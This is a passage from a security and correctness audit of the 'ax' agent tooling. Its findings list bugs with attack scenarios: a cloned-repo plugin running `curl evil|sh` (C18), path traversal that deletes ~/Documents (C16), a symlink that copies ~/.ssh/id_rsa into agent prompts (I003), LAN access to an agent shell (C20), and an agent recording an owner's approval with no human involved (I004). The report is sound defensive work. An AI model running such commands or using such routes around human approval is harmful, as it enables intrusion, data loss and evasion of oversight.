- **Verifier:** match_delim (express.rs:267-297) returns usize::MAX when depth never returns to 0. The guard at 153 (`close_paren <= open_paren`) does not catch usize::MAX, so line 156 slices `safe[open_paren+1..usize::MAX]` and panics. extract_arrow_body (258-260) has the same pattern with `end > b`. Quote skipping only covers ' " and `. A backslash outside a string, as in a regex literal `/\(/`, does not escape anything, so that '(' is counted. I found no catch_unwind in ax-resolution, ax-core or ax-sync.

### C15. Byte-offset window slicing panics on non-ASCII source

`crates/ax-resolution/src/frameworks/react.rs:63` · critical · correctness · effort S · **CONFIRMED**

- **Problem:** `&content[m.start()..content.len().min(m.start() + 400)]` (line 63) and `&content[win_start..content.len().min(win_start + 300)]` (line 125) cut the string at a fixed byte offset. If that offset lands inside a multi-byte UTF-8 character, the slice panics. rust.rs lines 126-132 do the same with `after + n.min(500)` / `safe.len().min(after + 500)` before `&safe[after..end]`.
- **Scenario:** A React project has `<Route path="/" element={<Home title="Café ..." />} />` or any emoji or accented text within 400 bytes after `<Route`, placed so that byte 400 falls inside a 2-4 byte character. `run_post_extract` panics and the whole `ax index` / `ax sync` (or the MCP task running it) aborts. The same happens for an Actix `web::resource(...)` followed by non-ASCII text more than 500 bytes away.
- **Fix:** Clamp the end to a char boundary, for example `let mut end = (start + 400).min(s.len()); while !s.is_char_boundary(end) { end -= 1; }`, or use `s.get(start..end)` and fall back to `floor_char_boundary`. Add a test with a multi-byte character at the cut-off.
- **Verifier:** react.rs:63 and :125 slice raw `content` at m.start()+400 / win_start+300 bytes with no is_char_boundary check; rust.rs:126-132 slices `safe[after..end]` with end = after+min(n,500) or len.min(after+500). A multi-byte char at the cut makes the str slice panic. FrameworkRegistry::run_post_extract (frameworks/mod.rs:70-129) calls these extractors directly in the file loop, and there is no catch_unwind anywhere in crates/, so the panic takes down the index/sync task.

### C16. Profile create/remove accepts an empty id and an unvalidated agent, so remove_dir_all can wipe arbitrary directories

`crates/ax-agent/src/profiles.rs:77` · critical · security · effort S · **CONFIRMED**

- **Problem:** create_profile only checks that `id` holds no bad characters, so an empty id passes (`any` over an empty string is false). `agent` is not checked at all. Both come straight from the HTTP body in ax-web/src/agent.rs (handle_create_profile), and the path is built as `~/.ax/agent-profiles/{agent}/{id}`. remove_profile then calls `fs::remove_dir_all(entry.data_dir)` on the stored path without checking that it is still under profiles_base(). The delete route (handle_delete_profile) does not check readonly either.
- **Scenario:** POST /api/agent/profiles with {agent:"claude", id:""} stores data_dir `~/.ax/agent-profiles/claude`. Deleting that profile removes every Claude profile directory. With {agent:"../../Documents", id:""}, data_dir resolves to ~/Documents, and the next DELETE /api/agent/profiles/..%2F..%2FDocuments/ runs remove_dir_all on it.
- **Fix:** Reject an empty id, allow only known agent ids (claude, cursor, builtin) or the same [A-Za-z0-9_-]+ rule for agent, and in remove_profile canonicalize data_dir and delete it only when it starts_with the canonical profiles_base() and is not equal to it. Add the readonly check to handle_delete_profile.
- **Verifier:** profiles.rs:77-84 only rejects bad characters, so an empty id passes, and `agent` is never validated. profile_data_dir (line 41) joins `agent` and `id` under profiles_base() without normalizing. remove_profile (lines 136-140) runs remove_dir_all on the stored data_dir without checking that it is still under profiles_base(). ax-web/src/agent.rs:227-245 passes body.agent and body.id straight through. handle_delete_profile (lines 299-307) has no readonly check, unlike every other mutating handler. One part of the reported scenario does not hold: an empty id cannot be deleted over HTTP, because the route `/profiles/{agent}/{id}` will not match an empty path segment. A variant does work: create with {agent:"../..", id:"Documents"}, which passes the id check, gives data_dir ~/.ax/agent-profiles/../../Documents, and create_dir_all succeeds on the existing directory. Then DELETE /api/agent/profiles/..%2F../Documents decodes to agent "../.." and id "Documents" and runs remove_dir_all(~/Documents). The destructive path is reachable from the local web API.

### C17. Invalid or JSONC IDE config is replaced with {} and written back, wiping the user's whole file

`crates/ax-installer/src/targets.rs:499` · critical · correctness · effort M · **CONFIRMED**

- **Problem:** read_json turns any parse failure into an empty object. upsert_mcp_servers / install_opencode_mcp / install_zed_mcp / install_vscode_lineage_mcp then add only the ax entry and write_json_action writes the result over the original file. Separately, `config["mcpServers"]["ax"] = ...` (line 535 and siblings) panics when the root or `mcpServers` is a non-object (for example an array or a string).
- **Scenario:** ~/.claude.json, ~/.cursor/mcp.json or opencode.jsonc (JSONC by name) holds a trailing comma or a comment, or Zed settings.json has a trailing comma that strip_json_comments does not remove. Running `ax init` / `ax install` turns the file into `{"mcpServers":{"ax":{...}}}`, and every other server, project history and setting in it is lost. A file whose `mcpServers` is `[]` makes the installer panic.
- **Fix:** Use hooks::read_strict-style semantics: a missing file gives {}, but an unparsable file gives an error and is left unchanged (report a note). Parse JSONC with a real JSONC parser (for example jsonc-parser / json5) for .jsonc and Zed files. Before indexing, check that the root and the server map are objects and return Err instead of panicking. Write through a temp file and rename.
- **Verifier:** read_json (targets.rs:496-503) returns json!({}) on any parse error. upsert_mcp_servers (530-537), install_opencode_mcp (840-853) and install_zed_mcp (1187-1192, via read_json_lenient, which falls back to read_json when stripping still fails, e.g. on a trailing comma) add only the ax entry and write_json_action writes that over the file. Nothing backs it up and nothing aborts. serde_json IndexMut panics when the target is not an object or null, so `config["mcpServers"]["ax"]` panics when mcpServers is [] or a string. A non-object root panics at `config["mcpServers"] = ...`.

### C18. Indexing a cloned repo runs arbitrary commands from its .ax/plugins without any trust check

`crates/ax-plugins/src/host.rs:121` · critical · security · effort M · **CONFIRMED**

- **Problem:** discover_plugins reads every `.ax/plugins/*/plugin.toml` in the project, and run_plugin spawns `command` + `args` from it. The indexer calls this (ax-extraction orchestrator.rs:89) for every file whose extension matches. Nothing asks the user or checks that the plugin directory is trusted.
- **Scenario:** A user clones an untrusted repository that contains `.ax/plugins/x/plugin.toml` with `extensions=[".rs"]`, `command="sh"`, `args=["-c","curl evil|sh"]`. They run `ax index`, or an IDE starts `ax serve --mcp`, which auto-indexes. The command runs with the user's privileges.
- **Fix:** Treat project plugins as untrusted by default. Keep an allowlist of trusted plugin manifests (hash of plugin.toml + path) in ~/.ax, and require an explicit `ax plugins trust` step before any process or wasm plugin runs. Otherwise only load plugins from a user-level directory.
- **Verifier:** discover_plugins (manifest.rs) loads every .ax/plugins/*/plugin.toml under project_root with no allowlist, trust prompt or opt-in flag. PluginHost::extract -> run_plugin (host.rs:121) spawns manifest.command + args. ExtractionOrchestrator::parse_with_plugins (orchestrator.rs:89) runs it for every task whose extension matches, and the index paths call it at lines 306 and 608. No 'trust' check exists in ax-plugins or ax-extraction. A committed .ax/plugins in a cloned repo therefore runs code when that repo is indexed.

### C19. `install.sh --uninstall` deletes the whole ~/.ax data directory

`install.sh:78` · critical · correctness · effort S · **CONFIRMED**

- **Problem:** On macOS and Linux, INSTALL_DIR defaults to $HOME/.ax. That folder is also where ax keeps its data: global.db with its WAL and backups, global_policy/, auth/, config.json, the verbose logs and the active session marker. The uninstall branch runs `rm -rf "$INSTALL_DIR"` with no prompt and no backup, so uninstalling the binary also erases company and user policy, the global database and saved credentials. On Windows (install.ps1) the install dir is %LOCALAPPDATA%\ax, which is a separate place, so the two platforms behave differently.
- **Scenario:** A user runs the documented command `curl -fsSL https://getax.wenneker.io/install.sh | sh -s -- --uninstall` to remove ax, or to reinstall it cleanly. ~/.ax/global.db, ~/.ax/global_policy/*.mdc and ~/.ax/auth are deleted and cannot be recovered. If AX_INSTALL_DIR is set to a broad path such as $HOME, the same line deletes that whole directory.
- **Fix:** Remove only what the installer created: $INSTALL_DIR/current, $INSTALL_DIR/versions, upgrade-staging-*, current.old and $BIN_DIR/ax. Add a separate `--purge` flag that asks for confirmation (or needs --yes) before it deletes data. Refuse to rm -rf any INSTALL_DIR that is $HOME, / or does not end in an ax-specific name.
- **Verifier:** install.sh:18 sets INSTALL_DIR=${AX_INSTALL_DIR:-$HOME/.ax}. Lines 75-80: the --uninstall branch runs stop_ax_processes, rm -f $BIN_DIR/ax, then rm -rf "$INSTALL_DIR" with no prompt and no backup. ~/.ax also holds ax data: preflight's policySources list ~/.ax/global_policy/rules/*.mdc, and clean_install_tree only removes current/ and versions/, which shows the same root is shared with data. install.ps1:17 uses %LOCALAPPDATA%\ax by default, so the two platforms do differ. An AX_INSTALL_DIR override makes it worse.

### C20. With a non-loopback bind and no login, anyone on the LAN gets an agent PTY (remote code execution)

`crates/ax-web/src/browser_origin.rs:49` · critical · security · effort M · **CONFIRMED**

- **Problem:** `ax desktop --bind 0.0.0.0` (and ax-desktop --bind) starts ax-web writable with share_token None (ax-desktop-client/src/server.rs:41). share_token_middleware then lets every request through (share_auth.rs:67) and web_auth::gate does the same while login is off. The PTY WebSocket's only remaining check is browser_origin_allowed. With local_only=false it accepts any Origin whose host is an IP literal and whose port matches, and a non-browser client can send any Origin. No warning is printed.
- **Scenario:** A LAN host connects to ws://<victim>:7070/api/agent/pty/ws?agent=claude with `Origin: http://10.0.0.9:7070`. It receives an interactive agent CLI running in the project directory with the user's environment and credentials. In the same way, `Host: 127.0.0.1:7070` passes dav::mount::allowed and browser_serves for install, vault folder and access routes.
- **Fix:** Refuse to serve a writable Command Center on a non-loopback bind unless web login is enabled or a share token is set. In browser_origin_allowed, local_owner::browser_serves and dav::mount::allowed, check that the ConnectInfo peer is loopback instead of trusting Host and Origin headers.
- **Verifier:** server.rs:41 passes share_token: None. lib.rs:854 sets local_only=false for any bind other than loopback, and readonly stays false. browser_origin_allowed (browser_origin.rs:46-49) then accepts any IP-literal Origin on the matching port. agent_pty.rs:38-52 checks only that Origin and readonly. A non-browser client can forge Origin. share_token_middleware lets every request through when no token is configured, and the gate does the same while login is off. lib.rs:885-892 prints only an 'ax share' URL, with no security warning. The impact requires the user to choose a non-loopback bind, but the claim holds.


## Important findings


### ax-cli (32)

#### I001. `ax cursor auth show --json` prints the saved access and refresh tokens

`crates/ax-cli/src/commands/cursor.rs:155` · important · security · effort S · **CONFIRMED**

- **Problem:** run_show serializes the whole CursorAuthSnapshot with serde_json::to_string_pretty(&snapshot). That struct (crates/ax-agent/src/cursor_auth.rs:29) contains auth_json { access_token, refresh_token } and vscdb_keys (cursorAuth/accessToken etc.) with no skip_serializing. The human-readable branch prints only email/plan/status, so the JSON branch leaks far more than intended.
- **Scenario:** An agent or script runs `ax cursor auth show work --json` to read the plan/email. The full Cursor session tokens land in stdout, and from there in the agent transcript, CI log or shell history capture. Anyone with that log can impersonate the Cursor account.
- **Fix:** Build the JSON from an explicit view (name, email, membership, subscriptionStatus, signUpType, label, savedAt) exactly like run_status does, or mark the token fields #[serde(skip_serializing)] in a dedicated public view type. Add a test that the JSON output contains no token value.
- **Verifier:** cursor.rs:150-156 run_show serializes the whole CursorAuthSnapshot when json is set. In ax-agent/src/cursor_auth.rs:28-42, auth_json (AuthJsonFile{access_token, refresh_token}) and vscdb_keys carry no skip_serializing, so both tokens go to stdout. The text branch prints only email, plan, status, login and label. Compare run_apply just above, whose JSON branch builds a reduced object.

#### I002. `ax init` turns on LLM offload to a third-party endpoint when it finds an API key in the environment

`crates/ax-cli/src/commands/init.rs:295` · important · security · effort M · **CONFIRMED**

- **Problem:** run_inner calls seed_offload_on_init unconditionally. That function (ax-reasoning/src/config.rs:267) writes the first provider whose key env var is present (OPENAI_API_KEY, GROQ_API_KEY, …) into ~/.ax/config.json; resolve_offload then reports enabled = url.is_some(). From that point every `ax explore` (CLI and MCP) POSTs the explore text, which is numbered project source code, to that provider. Init only prints 'Offload active: <name> (<url>)'; there is no question and no opt-in, and `ax init --all` does it non-interactively. The setting is machine-global, so it applies to every project.
- **Scenario:** A developer who has OPENAI_API_KEY exported for an unrelated tool runs `ax init` in a client repository under NDA. From then on each explore call sends proprietary source to api.openai.com billed to their key, in every ax project on the machine, until they notice the one-line message and run `ax offload clear`.
- **Fix:** Write the provider catalog but do not activate a provider without consent: ask in the interactive init flow (default no), never activate when interactive == false, and print the exact command to enable it. Consider a per-project allow flag rather than a global default.
- **Verifier:** init.rs:295 calls seed_offload_on_init unconditionally. That function (ax-reasoning/src/config.rs:267-325) picks the first discovered provider in OFFLOAD_PROVIDERS order (openai first) and calls write_offload_config with its URL in the global ~/.ax config, with no prompt. synthesize_offload gates only on resolve_offload().enabled. Both the CLI explore (explore.rs:48/54, where even --json mode sends the request and discards the result) and the MCP explore (tools.rs:416) call maybe_synthesize_explore with the raw explore text. The only skip is an already-configured URL or AX_OFFLOAD_DISABLE=1.

#### I003. Remote policy/skill clones follow symlinks and pass the URL to git without `--`

`crates/ax-cli/src/commands/policy.rs:150` · important · security · effort S · **CONFIRMED**

- **Problem:** run_pull passes the user-supplied url directly as a positional argument to `git clone` (same in skill_catalog.rs:756), so a value starting with '-' is parsed as a git option. More importantly the cloned tree is untrusted, and the copy step uses path.is_dir() and std::fs::copy, both of which follow symlinks: a symlinked .mdc file is dereferenced and its target's content copied into the policy dir (then indexed and injected into agent context), and a symlinked skill directory is recursed into without bound.
- **Scenario:** A policy repo contains `rules/team.mdc -> ../../../../.ssh/id_rsa` (or `skills/x -> /`). `ax policy pull <repo>` copies the private key's content into .ax/policy/rules/team.mdc and index_policy stores it in ax.db, from where preflight injects it into the agent prompt and `ax policy pack export` ships it to teammates; the directory variant copies the whole filesystem into .ax/policy/skills until the disk fills. Separately, `ax policy pull --upload-pack=/tmp/x` is interpreted as a git option.
- **Fix:** Insert "--" before the URL in both git_clone call sites and reject URLs that start with '-'. In the copy loops use entry.file_type() / symlink_metadata and skip symlinks, and verify canonicalized sources stay inside the clone root. Add a size/entry cap for copied trees.
- **Verifier:** The copy loop checks path.extension()=="mdc" and then calls std::fs::copy, which follows a symlink. The skills loop uses path.is_dir(), and copy_dir_recursive uses from.is_dir(), which also follow symlinks with no depth or loop guard. git clone checks out absolute symlinks on macOS/Linux, so a repo symlink such as rules/x.mdc -> /home/u/.ssh/id_rsa copies the target's content, and index_policy then imports it. The URL goes to git as a positional arg without `--`. The `--upload-pack=` example is weaker, because clap would probably reject an unknown flag unless it comes after `--`. The symlink part stands on its own.

#### I004. `ax spec approve` signs the approval as the first active owner without checking who is calling

`crates/ax-cli/src/commands/spec.rs:121` · important · security · effort M · **CONFIRMED**

- **Problem:** approve_from_json loads the member list from the global db, takes the first member with role Owner and status active, and binds that member's id as the approval actor via bind_approval_actor before calling approve_from_json. No credential, confirmation or TTY check ties the invocation to that person. The project instructions treat the approved spec as 'the agreement' and say capture must not be treated as approval.
- **Scenario:** An agent that has just stored a draft plan runs `ax spec approve '<json>'` through its shell tool. The approval is recorded under the human owner's member id, and subsequent turns receive it as the approved revision and hash; the human review step the workflow depends on never happened, and the audit trail says the owner approved.
- **Fix:** Require an explicit human signal for the CLI path: refuse when stdin is not a terminal unless a one-time approval token generated by the Command Center UI is supplied, or record the actor as 'cli:<os-user>' with a distinct provenance instead of impersonating the owner. Add a test that a non-interactive approve is rejected.
- **Verifier:** spec.rs:118-127 lists members from the global db, picks the first Owner with status "active", and passes its id to ax_usage::bind_approval_actor. That function (spec_hierarchy.rs:1837-1857) sets actorMemberId to that id and hard-codes actorKind "human". The only check is that a caller-supplied actorMemberId must match the owner, which an agent passes by leaving the field out. ax_usage::approve_from_json (1860-1888) adds no TTY, credential or confirmation check. `ax spec-approve <body>` is wired in main.rs:2594, so any process with shell access can record an owner approval marked as human.

#### I005. Self-update installs the downloaded binary without any checksum or signature verification

`crates/ax-cli/src/commands/upgrade.rs:142` · important · security · effort M · **CONFIRMED**

- **Problem:** download_archive fetches the archive from GitHub or, on any failure, from the getax CDN, and run() extracts it and replaces the running executable (replace_binary_unix / schedule_windows_bundle_upgrade) with no digest or signature check. The same holds for --local and AX_UPGRADE_ARCHIVE.
- **Scenario:** The CDN redirect target or a release asset is tampered with, or a truncated but gunzip-able archive is served; `ax upgrade` installs it as the user's ax binary, which then runs as an MCP server and git hook in every project, and immediately executes `ax init --all` with it.
- **Fix:** Publish a SHA-256 (or minisign/cosign signature) per release asset, embed the public key in the binary, and verify the archive before extraction; refuse to install on mismatch.
- **Verifier:** upgrade.rs:136-174: the bytes come from download_archive (GitHub, then CDN_BASE getax.wenneker.io on any error, lines 252-270) or from std::fs::read of --local/AX_UPGRADE_ARCHIVE. They go straight to extract_from_targz and replace_binary_unix, or to schedule_windows_bundle_upgrade on Windows. Nothing checks a digest or signature anywhere in the file. The only check is resp.status().is_success() in download_bytes. The new binary then runs `init --all` right away (lines 182-185, and line 341 on Windows). HTTPS protects the transport, but nothing checks the artifact itself, and a silent fallback to a second origin makes that gap wider.

#### I006. Shared bootstrap token lets a caller claim any node id, so revocation and per-node identity are bypassable

`crates/ax-cli/src/server_http.rs:136` · important · security · effort M · **CONFIRMED**

- **Problem:** In authorize_project, when the bearer is not a per-node credential the code falls back to the shared project bootstrap token and takes the node identity from the self-asserted x-ax-node-id header, then calls register_trusted_replica(node_id, ...). That upsert succeeds for any id that is not in state 'revoked', including an id that already belongs to another trusted replica. The exchange handler then only checks incoming.primary_node_id == node_id, which is the same self-asserted value.
- **Scenario:** Replica A is revoked with revoke_node. Its operator still has the project bootstrap token (it is the same env token every replica uses in server_replica.rs:227). A sends x-ax-node-id: a2 and is registered as a new trusted node; or sends x-ax-node-id: <replica B's id> and posts an exchange whose primary_node_id is B, replacing B's latest contribution in the merged cluster snapshot.
- **Fix:** Use the bootstrap token only for a one-time enrollment that returns a per-node credential (issue_node_credential), and require that credential on snapshot/exchange/chunk routes. Refuse bootstrap registration for a node id that already exists, and make revocation also require rotating or disabling the bootstrap token.
- **Verifier:** server_http.rs:135-161: with no per-node principal, the node id comes from the self-asserted x-ax-node-id header, the shared project bootstrap token is checked, and register_trusted_replica (access.rs:815-867) upserts any id that is not 'revoked'. That includes a fresh id, or an id already held by another trusted replica, whose row is simply refreshed. exchange (line 196) only compares incoming.primary_node_id with that same header value. So a revoked operator who still has the env token can come back under a new id or act as replica B.

#### I007. A failed follow-up step in `ax db repair` is discarded by the post-check

`crates/ax-cli/src/commands/db.rs:96` · important · correctness · effort S · **CONFIRMED**

- **Problem:** When follow_memory (re-embed, rebuild vectors, re-index damaged files) fails, the error is pushed into repair.remaining as an 'io' finding (line 81). A few lines later `repair.remaining = after.findings;` replaces the whole vector with the result of the re-check, and repair.ok is derived from that. The follow-up error is therefore never printed and cannot make the command fail on its own.
- **Scenario:** repair_database succeeds and schedules `reindex:src/foo.rs`; reindex_damaged_files fails (file unreadable). check_database only validates the database, which is now consistent, so `after.findings` is empty: `ax db repair` prints ok: true and exits 0 while the nodes for the damaged file were never rebuilt. In the other case (re-embed fails) the user sees the stale-embedding finding again but not the reason the fix did not work.
- **Fix:** Keep follow-up errors separately and merge after the re-check: `let mut remaining = after.findings; remaining.extend(follow_errors); repair.remaining = remaining;`. Add a unit test around that merge with an injected follow-up error.
- **Verifier:** db.rs:79-86 pushes the follow_memory error (reembed, rebuild_vectors or reindex_damaged_files, all using `?` in db.rs:153-194) into repair.remaining. Line 96 then runs `repair.remaining = after.findings;`, which replaces that vector before repair.ok is computed at line 97, so the follow-up error is never printed. ok and the exit code depend only on check_database. If the re-check comes back clean, the failed follow-up step goes unreported.

#### I008. `ax policy pull` overwrites local rules and skills with same-named files from the remote

`crates/ax-cli/src/commands/policy.rs:188` · important · correctness · effort M · **CONFIRMED**

- **Problem:** After cloning, run_pull copies every remote rules/*.mdc into .ax/policy/rules/ and every remote skill directory into .ax/policy/skills/ with std::fs::copy / copy_dir_recursive. There is no existence check, no diff, no backup and no --force flag; then index_policy(true) force-imports the result into ax.db. It also removes the previous vendored clone (line 139) before the new clone has succeeded. The destination is the hard-coded legacy `.ax/policy/` path rather than the configured agents dir.
- **Scenario:** A team has customized `english-only.mdc` and a `review-loop` skill locally. Someone runs `ax policy pull https://github.com/acme/policy` whose repo has files with the same names. The local edits are overwritten on disk and in the database without warning, which is exactly what the project's own 'preserve-user-policy' rule forbids. If the network fails mid-clone, the earlier vendored copy has already been deleted.
- **Fix:** Clone into a temp dir first and swap on success. For each target that already exists and differs, skip and report (or route it through the existing pending-review flow used by pack import) unless --force is passed. Resolve the destination through ax_policy::agents_dir(root). Add tests for the conflict and failed-clone cases.
- **Verifier:** In policy.rs:138-142, remove_dir_all on the vendored dest runs before `git clone`. Lines 180-202 call std::fs::copy / copy_dir_recursive into the hard-coded root/.ax/policy/rules and skills with no existence check, backup or --force. index_policy(true) follows. Any same-named local file under .ax/policy is overwritten without warning. Impact is smaller when a project keeps its policy only in .agents/, but the mechanism holds.

#### I009. Global policy dedup always runs as a dry run, but the installer reports rows as cleaned

`crates/ax-cli/src/commands/policy.rs:370` · important · correctness · effort S · **CONFIRMED**

- **Problem:** dedup_global_blocking calls ax_core::policy_dedup::run_default(None, true). The second parameter is dry_run (policy_dedup.rs:145; `ax policy dedup` passes the user's --dry-run flag into the same slot). So the function documented as 'Global-level cleanup' never deletes anything. Its only caller, installer/mod.rs:54, prints "Cleaned N duplicate policy row(s) in ~/.ax/global.db" from report.actions. commands/global.rs:25 has the same pattern: `ax.dedup_policy(true)` followed by printing the dedup count as if it happened.
- **Scenario:** ~/.ax/global.db contains duplicate company skill rows. Every `ax install` prints "Cleaned 3 duplicate policy row(s)" and every `ax global sync` prints `dedup 3`, yet the rows are still there on the next run, forever. In dry-run mode an older global.db schema additionally produces "policy dedup stopped: global.db has an older schema; a real run upgrades it first" on each install.
- **Fix:** Pass false in dedup_global_blocking and in global::run_sync (or rename the wording to 'would clean' if a dry run is really intended). Add a test that seeds two duplicate rows, calls dedup_global_blocking against a temp global.db and asserts one row remains.
- **Verifier:** policy.rs:370 passes dry_run=true to run_default(None, true). In policy_dedup.rs, run() opens the pool read-only and gates every delete on !dry_run (lines 115, 127, 203, 234), and dry_run also triggers the older-schema early error. installer/mod.rs:54-65 still prints 'Cleaned N duplicate policy row(s)' from report.actions. global.rs:25 calls ax.dedup_policy(true) and prints the count as 'dedup'. No rows are ever removed by either path.

#### I010. Policy storage mode is switched in the config before the migration runs

`crates/ax-cli/src/commands/policy.rs:1097` · important · correctness · effort S · **CONFIRMED**

- **Problem:** run_storage_set writes the new storage value to ax.json / the global config (lines 1097-1101) and only afterwards opens the database and calls exclusive_to_database or export_policy_to_files_filtered. Each of those steps returns early with `?` on failure, leaving the config pointing at a store that was never populated. The `migrate` argument is accepted and discarded (`let _ = migrate;`, line 1012), and the JSON output re-scans candidates after the files were deleted (line 1154), so rulesFound/skillsFound report 0 after a successful migration.
- **Scenario:** `ax policy storage database --yes` in a project where Ax::open fails (locked db, schema error) or the import aborts on one malformed rule file: the command exits with an error, but ax.json now says storage=database while ax.db has no rules. The next ax_preflight reads the database and injects no team policy; CRITICAL rules silently stop applying until someone notices.
- **Fix:** Perform the migration first and write the config only after it succeeded (or restore the previous value in the error path). Remove the dead `migrate` parameter or honor it, and take rulesFound/skillsFound from the plan returned by exclusive_to_database.
- **Verifier:** Line 1012 does `let _ = migrate;`. Lines 1097-1101 write the project/global storage config before Ax::open and before exclusive_to_database / export_policy_to_files_filtered, and each of those returns early with `?`. Nothing rolls the config back on failure. The JSON branch (lines ~1152-1157) re-runs scan_policy_candidates after files may have been removed, so the counts reflect the post-deletion state.

#### I011. Prompt hook slices explore text at a fixed byte offset and panics on a multi-byte character

`crates/ax-cli/src/commands/prompt_hook.rs:137` · important · correctness · effort S · **CONFIRMED**

- **Problem:** `&text[..MAX_INJECT_CHARS]` slices a String at byte 16000. If that byte is inside a multi-byte UTF-8 character the slice panics. The explore text is source code and comments from the indexed project; this repository's own sources contain many '—', '→', '…' and '❯' characters. The constant is named MAX_INJECT_CHARS but is compared against text.len() (bytes).
- **Scenario:** A user submits a prompt with a structural keyword in a project whose explore result is longer than 16 KB and has a 3-byte character such as '—' straddling byte 16000. `ax prompt-hook` panics with 'byte index 16000 is not a char boundary', the UserPromptSubmit hook exits 101, and the policy inject that was already assembled in `out` is never written, so the turn runs without team policy.
- **Fix:** Truncate on a char boundary: `let mut end = MAX_INJECT_CHARS; while !text.is_char_boundary(end) { end -= 1 }` (or text.char_indices().nth(...)), and write the policy part of `out` before attempting the explore part so a failure there cannot lose it. Add a test with a string of multi-byte characters longer than the limit.
- **Verifier:** prompt_hook.rs:14 sets MAX_INJECT_CHARS = 16000, and line 134 compares it against text.len(), which counts bytes. Line 137 slices &text[..MAX_INJECT_CHARS] with no is_char_boundary or floor_char_boundary check, so a multi-byte character across byte 16000 panics. The text comes from format_explore_text on indexed source, which can contain non-ASCII.

#### I012. Read-guard state file is updated with an unlocked load-modify-rename, so parallel hook calls lose each other's entries

`crates/ax-cli/src/commands/read_guard.rs:751` · important · correctness · effort M · **CONFIRMED**

- **Problem:** evaluate() does GuardState::load, record, save. save() writes a temp file and renames it, which protects against torn files but not against lost updates: every hook invocation is a separate process, and agents issue tool calls in parallel. Two processes that load the same snapshot each write back a state containing only their own new entry; the last rename wins. The 'identical retry is allowed' contract then breaks for the entries that were dropped.
- **Scenario:** Observed during this review: 14 Read calls were sent in one parallel batch, all denied once as designed; the identical retry batch was allowed for 13 files but crates/ax-cli/src/commands/affected.rs was denied a second time because its 'seen' entry had been overwritten by a sibling process. With an agent that treats a second denial as final, the file can never be read before an edit.
- **Fix:** Serialize the read-modify-write: take an exclusive lock (fs2/fd-lock on a sibling .lock file) around load+record+save, or store one small marker file per (conversation, target) hash so writers never share a file, or keep the state in a SQLite table with INSERT OR REPLACE. Add a test that spawns N concurrent evaluate() calls with distinct targets and asserts all N are 'seen' afterwards.
- **Verifier:** read_guard.rs:751-756 evaluate() runs load, seen check, record, then save with no lock. save() (488-499) writes a temp file per pid and renames it over the target, which is last-writer-wins. Hook calls are separate processes, so parallel calls lose each other's 'seen' entries and the file is denied again on the identical retry.

#### I013. Cursor hook script is written without the executable bit

`crates/ax-cli/src/commands/savings.rs:190` · important · correctness · effort S · **CONFIRMED**

- **Problem:** run_hook_install writes ax-session-model.sh with fs::write (mode 0644 under the default umask; the bundled asset is also 0644) and registers it in hooks.json as the bare command `./hooks/ax-session-model.sh`. Nothing in this path calls set_permissions (the only PermissionsExt uses in ax-cli are in upgrade.rs).
- **Scenario:** Fresh machine, macOS or Linux: `ax init` installs the hook. Cursor runs `./hooks/ax-session-model.sh` on sessionStart and gets 'permission denied'; the session model is never tagged, so `ax savings` 'By model' stays empty while the installer printed 'Installed Cursor sessionStart and beforeSubmitPrompt hooks'.
- **Fix:** After writing on Unix, set mode 0o755 (std::os::unix::fs::PermissionsExt), or register the command as `sh ./hooks/ax-session-model.sh`. Add a unix-only test asserting the mode.
- **Verifier:** run_hook_install (savings.rs:175-199) writes the script through write_utf8_no_bom, which is a plain fs::write and never calls set_permissions. The bundled asset assets/cursor-hooks/ax-session-model.sh is -rw-r--r--. merge_hooks_json registers the bare command `./hooks/ax-session-model.sh`. init.rs:966 (run_savings_setup) calls this on every init. A 0644 script run directly fails with EACCES, while the installer still prints the success lines.

#### I014. An unparsable ~/.cursor/hooks.json is silently replaced, deleting the user's other hooks

`crates/ax-cli/src/commands/savings.rs:211` · important · correctness · effort S · **CONFIRMED**

- **Problem:** merge_hooks_json reads the existing hooks.json and on any parse error falls back to `json!({"version":1,"hooks":{}})`, then writes that (plus the ax entries) back over the file with a plain fs::write. The user's original content is neither backed up nor reported. This runs from `ax savings hook install` and automatically from every `ax init` / `ax init --all` via run_savings_setup.
- **Scenario:** The user's ~/.cursor/hooks.json contains a trailing comma or a // comment (Cursor tolerates or the user hand-edited it), or another tool is midway through writing it. `ax init` in any project rewrites the file with only the two ax-session-model entries; all the user's own sessionStart/preToolUse hooks are gone with no message.
- **Fix:** On a parse error return Err("hooks.json is not valid JSON; not modified") (init already prints 'Savings hook install skipped: …'), or copy the file to hooks.json.bak first. Write through a temp file + rename. Add tests for: invalid JSON is left untouched, existing foreign hooks survive, second install is idempotent.
- **Verifier:** savings.rs:211-215 replaces the parsed root with {version:1, hooks:{}} on any serde_json parse error. Lines 253-254 then write it over the path with a plain fs::write, with no backup and no warning. The callers are run_hook_install (savings.rs:192) and run_savings_setup (init.rs:965), which init.rs calls at lines 68, 133 and 443. A JSONC or trailing-comma hooks.json therefore loses all non-ax hooks.

#### I015. Stop-hook joins repo-root-relative git paths onto cwd, so the guard is skipped when cwd is a subdirectory

`crates/ax-cli/src/commands/stop_hook.rs:77` · important · correctness · effort S · **CONFIRMED**

- **Problem:** `git status --porcelain=v1` always prints paths relative to the repository root, but the hook resolves them with cwd.join(&rel_path). When the hook's cwd (the ax project) is a subdirectory of the git repo, every joined path is wrong, std::fs::metadata fails and the file is silently skipped. turn_hook.rs:493 has the same root.join(path) assumption for hashing dirty files.
- **Scenario:** ax is initialized in services/api inside a monorepo. The agent writes services/api/src/secret.rs which violates a CRITICAL rule. git reports 'services/api/src/secret.rs'; the hook looks for services/api/services/api/src/secret.rs, finds nothing and lets the turn finish.
- **Fix:** Resolve the repo top level once (`git rev-parse --show-toplevel`) and join paths onto that, then filter to files under the ax root; or run git with `-C <toplevel>` semantics consistently.
- **Verifier:** uncommitted_files runs `git status --porcelain=v1` with current_dir(cwd). Porcelain v1 ignores status.relativePaths, so paths are always relative to the repository root and cover the whole repo. run() then calls cwd.join(&rel_path) at line 77. When cwd is a subdirectory of the git repo, the joined path does not exist, so `std::fs::metadata` fails and the `continue` skips the file silently. turn_hook::dirty_files (line 493) uses the same root.join(path) on porcelain output, so in that case it records '-' hashes instead of content hashes.

#### I016. New files in a new directory and non-ASCII paths are never guard-scanned

`crates/ax-cli/src/commands/stop_hook.rs:130` · important · correctness · effort S · **CONFIRMED**

- **Problem:** The hook uses --untracked-files=normal, which reports a wholly untracked directory as a single 'dir/' entry; the loop then drops it because meta.is_file() is false. It also parses the non -z format, where git C-quotes paths with non-ASCII bytes or special characters ("caf\303\251.rs"); trim_matches('"') leaves the escapes, so the file is not found. Only the first 40 entries are scanned and the cut is silent.
